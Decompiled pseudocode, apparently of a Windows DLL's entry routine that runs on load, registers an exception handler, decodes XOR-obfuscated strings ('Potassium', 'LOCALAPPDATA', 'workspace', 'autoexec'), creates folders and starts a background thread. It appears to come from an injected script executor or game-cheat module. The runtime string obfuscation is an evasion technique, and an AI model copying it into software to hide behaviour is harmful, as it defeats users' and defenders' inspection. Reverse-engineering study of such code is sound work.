__int64 __fastcall sub_1801F64C0(__int64 a1, int a2, __int64 *a3)
{
  char *v3; // rax
  size_t v4; // rax
  __int64 v5; // rbx
  size_t v6; // rax
  __int64 v7; // rbx
  void *v8; // rcx
  size_t v9; // rax
  __int64 v10; // rbx
  size_t v11; // rax
  void *v12; // rcx
  void *v14; // [rsp+30h] [rbp-D0h] BYREF
  __int64 (__fastcall ***v15)(); // [rsp+38h] [rbp-C8h]
  char ThrdAddr[16]; // [rsp+40h] [rbp-C0h] BYREF
  _Thrd_t v17; // [rsp+50h] [rbp-B0h] BYREF
  char v18[32]; // [rsp+60h] [rbp-A0h] BYREF
  char Str[16]; // [rsp+80h] [rbp-80h] BYREF
  char VarName[16]; // [rsp+90h] [rbp-70h] BYREF
  _BYTE v21[32]; // [rsp+A0h] [rbp-60h] BYREF
  _BYTE v22[32]; // [rsp+C0h] [rbp-40h] BYREF
  _BYTE Src[32]; // [rsp+E0h] [rbp-20h] BYREF
  _BYTE v24[32]; // [rsp+100h] [rbp+0h] BYREF

  if ( a2 == 1 )
  {
    qword_1804F56F8 = a1;
    qword_1804F5688 = *a3;
    AddVectoredExceptionHandler(1u, Handler);
    *(_QWORD *)Str = 0xDBF78A937CFAE777uLL;
    *(_QWORD *)&Str[8] = 0xACD1FB7DA5A8ACD5uLL;
    *(_QWORD *)ThrdAddr = 0xAE9EF9E01D8E8827uLL;
    *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACB8uLL;
    *(__m128 *)Str = _mm_xor_ps(*(__m128 *)Str, *(__m128 *)ThrdAddr);
    strlen(Str);
    sub_1801F75A0(Src);
    *(_QWORD *)VarName = 0xFECEB8AC5CCDC76BuLL;
    *(_QWORD *)&VarName[8] = 0xACD1FB7DE4FCEDFCuLL;
    *(_QWORD *)ThrdAddr = 0xAE9EF9E01D8E8827uLL;
    *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACB8uLL;
    *(__m128 *)VarName = _mm_xor_ps(*(__m128 *)VarName, *(__m128 *)ThrdAddr);
    v3 = getenv(VarName);
    strlen(v3);
    sub_1801F75A0(v22);
    sub_1801F5B70(v24);
    sub_1801F7350(v22);
    sub_1801F7350(Src);
    *(_QWORD *)ThrdAddr = 0xCDFF899376FCE750uLL;
    *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACDDuLL;
    v17._Hnd = (void *)0xAE9EF9E01D8E8827LL;
    *(_QWORD *)&v17._Id = 0xACD1FB7DA5A8ACB8uLL;
    *(__m128 *)ThrdAddr = _mm_xor_ps(*(__m128 *)ThrdAddr, (__m128)v17);
    v4 = strlen(ThrdAddr);
    v17._Hnd = ThrdAddr;
    *(_QWORD *)&v17._Id = v4;
    sub_1801F75A0(v18);
    v5 = sub_1801F5B70(v21);
    v14 = nullptr;
    v15 = &off_1804E5880;
    sub_1801F61C0(v5, &v14);
    if ( (_DWORD)v14 != 0 )
      sub_1801F60C0("create_directories", &v14, v5);
    sub_1801F7350(v21);
    sub_1801F7350(v18);
    *(_QWORD *)ThrdAddr = 0xCDFF899376FCE750uLL;
    *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACDDuLL;
    v17._Hnd = (void *)0xAE9EF9E01D8E8827LL;
    v14 = (void *)0xACD1FB7DA5A8ACB8LL;
    *(_QWORD *)&v17._Id = 0xACD1FB7DA5A8ACB8uLL;
    *(__m128 *)ThrdAddr = _mm_xor_ps(*(__m128 *)ThrdAddr, (__m128)v17);
    v6 = strlen(ThrdAddr);
    v17._Hnd = ThrdAddr;
    *(_QWORD *)&v17._Id = v6;
    sub_1801F75A0(v18);
    v7 = sub_1801F5B70(v21);
    if ( &xmmword_1804E5A10 != (__int128 *)v7 )
    {
      if ( *((_QWORD *)&xmmword_1804E5A20 + 1) > 7u )
      {
        v8 = (void *)xmmword_1804E5A10;
        if ( (unsigned __int64)(2LL * *((_QWORD *)&xmmword_1804E5A20 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(xmmword_1804E5A10 - *(_QWORD *)(xmmword_1804E5A10 - 8) - 8) > 0x1F )
            __fastfail(5u);
          v8 = *(void **)(xmmword_1804E5A10 - 8);
        }
        j_j_free_0_0(v8);
      }
      *(_QWORD *)&xmmword_1804E5A20 = 0;
      *((_QWORD *)&xmmword_1804E5A20 + 1) = 7;
      LOWORD(xmmword_1804E5A10) = 0;
      xmmword_1804E5A10 = *(_OWORD *)v7;
      xmmword_1804E5A20 = *(_OWORD *)(v7 + 16);
      *(_QWORD *)(v7 + 16) = 0;
      *(_QWORD *)(v7 + 24) = 7;
      *(_WORD *)v7 = 0;
    }
    sub_1801F7350(v21);
    sub_1801F7350(v18);
    *(_QWORD *)ThrdAddr = 0xCDFB818572FAFD46uLL;
    *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACB8uLL;
    v17._Hnd = (void *)0xAE9EF9E01D8E8827LL;
    v14 = (void *)0xACD1FB7DA5A8ACB8LL;
    *(_QWORD *)&v17._Id = 0xACD1FB7DA5A8ACB8uLL;
    *(__m128 *)ThrdAddr = _mm_xor_ps(*(__m128 *)ThrdAddr, (__m128)v17);
    v9 = strlen(ThrdAddr);
    v17._Hnd = ThrdAddr;
    *(_QWORD *)&v17._Id = v9;
    sub_1801F75A0(v18);
    v10 = sub_1801F5B70(v21);
    v14 = nullptr;
    v15 = &off_1804E5880;
    sub_1801F61C0(v10, &v14);
    if ( (_DWORD)v14 == 0 )
    {
      sub_1801F7350(v21);
      sub_1801F7350(v18);
      *(_QWORD *)ThrdAddr = 0xCDFB818572FAFD46uLL;
      *(_QWORD *)&ThrdAddr[8] = 0xACD1FB7DA5A8ACB8uLL;
      v17._Hnd = (void *)0xAE9EF9E01D8E8827LL;
      v14 = (void *)0xACD1FB7DA5A8ACB8LL;
      *(_QWORD *)&v17._Id = 0xACD1FB7DA5A8ACB8uLL;
      *(__m128 *)ThrdAddr = _mm_xor_ps(*(__m128 *)ThrdAddr, (__m128)v17);
      v11 = strlen(ThrdAddr);
      v17._Hnd = ThrdAddr;
      *(_QWORD *)&v17._Id = v11;
      sub_1801F75A0(v18);
      v10 = sub_1801F5B70(v21);
      if ( &xmmword_1804E59F0 != (__int128 *)v10 )
      {
        if ( *((_QWORD *)&xmmword_1804E5A00 + 1) > 7u )
        {
          v12 = (void *)xmmword_1804E59F0;
          if ( (unsigned __int64)(2LL * *((_QWORD *)&xmmword_1804E5A00 + 1) + 2) >= 0x1000 )
          {
            if ( (unsigned __int64)(xmmword_1804E59F0 - *(_QWORD *)(xmmword_1804E59F0 - 8) - 8) > 0x1F )
              __fastfail(5u);
            v12 = *(void **)(xmmword_1804E59F0 - 8);
          }
          j_j_free_0_0(v12);
        }
        *(_QWORD *)&xmmword_1804E5A00 = 0;
        *((_QWORD *)&xmmword_1804E5A00 + 1) = 7;
        LOWORD(xmmword_1804E59F0) = 0;
        xmmword_1804E59F0 = *(_OWORD *)v10;
        xmmword_1804E5A00 = *(_OWORD *)(v10 + 16);
        *(_QWORD *)(v10 + 16) = 0;
        *(_QWORD *)(v10 + 24) = 7;
        *(_WORD *)v10 = 0;
      }
      sub_1801F7350(v21);
      sub_1801F7350(v18);
      v14 = (void *)sub_1803DA590(1u);
      *(_QWORD *)ThrdAddr = beginthreadex(nullptr, 0, sub_1801F7680, v14, 0, (unsigned int *)&ThrdAddr[8]);
      if ( *(_QWORD *)ThrdAddr != 0 )
      {
        if ( *(_DWORD *)&ThrdAddr[8] != 0 )
        {
          v17 = *(_Thrd_t *)ThrdAddr;
          if ( Thrd_detach(&v17) == 0 )
          {
            sub_1801F7350(v24);
            return 1;
          }
        }
        std::_Throw_Cpp_error(1);
      }
      *(_DWORD *)&ThrdAddr[8] = 0;
      std::_Throw_Cpp_error(6);
    }
    sub_1801F60C0("create_directories", &v14, v10);
  }
  return 1;
}
